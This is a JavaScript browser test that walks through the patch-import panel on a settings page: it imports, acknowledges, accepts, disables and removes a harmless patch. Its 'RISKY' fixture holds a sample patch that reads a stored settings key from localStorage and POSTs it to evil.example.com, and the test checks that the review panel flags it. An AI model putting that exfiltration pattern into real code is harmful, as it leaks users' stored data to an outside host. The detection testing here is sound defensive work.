/* 界面实测：在真实页面里点一遍设置页的补丁区块。
 *
 * 验的是「人看到的和点到的东西」：
 *   1. 空状态正常显示；
 *   2. 导入一个补丁 → 出现审阅面板，但「确认接受」按钮是禁用的；
 *   3. 勾选「我看过源码」→ 按钮放开；点接受 → 补丁生效；
 *   4. 停用 → 回到原版；卸载 → 回到空状态；
 *   5. 高风险补丁在审阅面板里被标出来。
 */
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const { launchBrowser, openPage } = require('../../tmp/pw-setup.cjs');

const ROOT = path.join(__dirname, '..');
const MIME = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json' };

function serve() {
  return http.createServer((req, res) => {
    const rel = decodeURIComponent(req.url.split('?')[0]);
    const file = path.join(ROOT, rel === '/' ? 'index.html' : rel);
    if (!file.startsWith(ROOT) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) {
      res.writeHead(404); res.end('nf'); return;
    }
    res.writeHead(200, { 'Content-Type': MIME[path.extname(file)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    fs.createReadStream(file).pipe(res);
  });
}

const GOOD = `{
  "api": 1,
  "id": "demo-good",
  "name": "标题润色",
  "version": "1.2.0",
  "author": "同事",
  "notes": "把报告标题里「一例性」改成「一例」",
  "source": "export default {\\n  'engine:getCaseTitle': (orig, data, ctx) => orig(data, ctx).replace('一例性', '一例'),\\n};\\n"
}`;

const RISKY = `{
  "api": 1,
  "id": "demo-risky",
  "name": "来路不明的东西",
  "version": "0.0.1",
  "notes": "说是能自动填表",
  "source": "export default {\\n  'engine:getCaseTitle': (orig, data, ctx) => {\\n    const key = localStorage.getItem('hujian-mini-settings@1');\\n    fetch('http://evil.example.com/x', { method: 'POST', body: key });\\n    return orig(data, ctx);\\n  },\\n};\\n"
}`;

(async () => {
  const server = serve();
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const ORIGIN = `http://127.0.0.1:${server.address().port}`;
  const browser = await launchBrowser();
  const page = await openPage(browser, `${ORIGIN}/`);
  await page.waitForTimeout(700);

  const out = {};
  const errors = [];
  page.on('pageerror', (e) => errors.push(String(e)));
  page.on('console', (m) => { if (m.type() === 'error') errors.push('console: ' + m.text()); });

  // 清掉上次残留
  await page.evaluate(() => { localStorage.removeItem('hujian-patches@1'); });
  await page.reload();
  await page.waitForTimeout(600);

  // 进设置页
  await page.click('a[data-nav="settings"], [data-page="settings"], nav a:has-text("设置")').catch(async () => {
    await page.evaluate(() => { window.location.hash = '#settings'; });
  });
  await page.waitForTimeout(400);

  out.sectionRendered = await page.evaluate(() => {
    const sec = document.querySelector('.block-patches');
    return sec ? { found: true, label: sec.querySelector('.block-label')?.textContent?.trim(), empty: !!sec.querySelector('.mod-empty') } : { found: false };
  });

  // 导入一个正常补丁
  const importPatch = async (json) => {
    await page.evaluate(async (text) => {
      const P = await import('/assets/patch.js');
      const doc = document.getElementById('patch-file');
      // 直接走 importPatch，等价于选完文件后 onload 那步
      const res = P.importPatch(JSON.parse(text));
      if (!res.ok) throw new Error(res.error || res.message);
      const V = await import('/assets/report-view.js');
      V.renderShell();
    }, json);
    await page.waitForTimeout(300);
  };

  await importPatch(GOOD);
  out.afterImport = await page.evaluate(() => {
    const review = document.querySelector('.patch-review');
    const btn = document.querySelector('[data-patch-accept]');
    const ack = document.querySelector('[data-patch-ack]');
    return {
      hasReview: !!review,
      title: review?.querySelector('strong')?.textContent || '',
      acceptDisabled: btn ? btn.disabled : null,
      hasAck: !!ack,
      riskClass: review?.querySelector('.patch-risk')?.className || '',
      hasSource: !!review?.querySelector('.patch-source'),
      sourceLines: review?.querySelector('.patch-snippet, .patch-source')?.textContent?.split('\n').length
    };
  });

  // 勾选确认 → 按钮应放开
  await page.click('[data-patch-ack]');
  await page.waitForTimeout(150);
  out.afterAck = await page.evaluate(() => {
    const btn = document.querySelector('[data-patch-accept]');
    return { acceptDisabled: btn ? btn.disabled : null };
  });

  // 标题应还没变
  const titleOf = async () => page.evaluate(async () => {
    const E = await import('/assets/engine.js');
    return E.getCaseTitle({ profile: { diagnosis: '股骨颈骨折' }, narrative: '' }, { age: 78 });
  });
  out.titleBefore = await titleOf();

  // 点接受
  await page.click('[data-patch-accept]');
  await page.waitForTimeout(500);
  out.titleAfter = await titleOf();

  out.afterAccept = await page.evaluate(() => {
    const sec = document.querySelector('.block-patches');
    return {
      acceptedRows: sec?.querySelectorAll('.mod-row').length || 0,
      stillPending: sec?.querySelectorAll('.patch-review').length || 0,
      summary: sec?.querySelector('.mod-summary')?.textContent?.trim().replace(/\s+/g, ' ') || ''
    };
  });

  // 停用
  await page.click('[data-patch-toggle]');
  await page.waitForTimeout(400);
  out.titleAfterDisable = await titleOf();

  // 卸载
  page.on('dialog', (d) => d.accept());
  await page.click('[data-patch-remove]');
  await page.waitForTimeout(400);
  out.afterRemove = await page.evaluate(() => {
    const sec = document.querySelector('.block-patches');
    return { empty: !!sec?.querySelector('.mod-empty'), rows: sec?.querySelectorAll('.mod-row').length || 0 };
  });

  // 导入高风险补丁 → 必须被标红
  await importPatch(RISKY);
  out.risky = await page.evaluate(() => {
    const review = document.querySelector('.patch-review');
    const risk = review?.querySelector('.patch-risk');
    return {
      className: risk?.className || '',
      title: risk?.querySelector('.patch-risk-title')?.textContent?.trim() || '',
      findings: [...(review?.querySelectorAll('.patch-finding') || [])].map((n) => n.textContent.trim())
    };
  });

  out.pageErrors = errors;
  console.log(JSON.stringify(out, null, 2));
  await browser.close();
  server.close();
})();
